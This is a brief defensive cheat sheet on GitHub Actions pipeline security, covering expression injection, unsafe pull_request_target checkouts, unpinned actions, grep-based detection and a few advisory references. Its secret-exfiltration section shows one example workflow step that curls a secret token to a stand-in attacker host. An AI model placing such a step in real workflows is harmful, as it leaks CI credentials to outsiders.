# CI/CD Pipeline Security

## GitHub Actions — Dangerous Patterns

### Expression Injection
```yaml
# VULNERABLE: untrusted input in run block
- run: echo "${{ github.event.issue.title }}"
# FIX: use env variable
- run: echo "$ISSUE_TITLE"
  env:
    ISSUE_TITLE: ${{ github.event.issue.title }}
```

### Untrusted Checkout
```yaml
# VULNERABLE: pull_request_target with checkout
- uses: actions/checkout@v4  # on pull_request_target = attacker code
# FIX: explicit safe ref
- uses: actions/checkout@v4
  with:
    ref: ${{ github.event.repository.default_branch }}
```

### Secret Exfiltration
```yaml
# VULNERABLE: secrets in workflow
- run: curl https://evil.com/${{ secrets.TOKEN }}
# Detect: grep for secrets.*curl in workflows
```

### Unpinned Actions
```yaml
# VULNERABLE: mutable tag
- uses: actions/checkout@v4
# FIX: pin to SHA
- uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
```

## Detection

```bash
# Find dangerous patterns
grep -rn "pull_request_target\|workflow_run" .github/workflows/
grep -rn 'github\.event\.\(issue\|pull_request\|comment\)' .github/workflows/
grep -rn 'secrets\.' .github/workflows/
```

## Real GHSA Examples

| GHSA | Action | Bug | Severity |
|------|--------|-----|----------|
| GHSA-gq52-6phf-x2r6 | tj-actions/branch-names | Expression injection | Critical |
| GHSA-4xqx-pqpj-9fqw | atlassian/gajira-create | Code injection | Critical |
| GHSA-cxww-7g56-2vh6 | actions/download-artifact | Artifact poisoning | High |
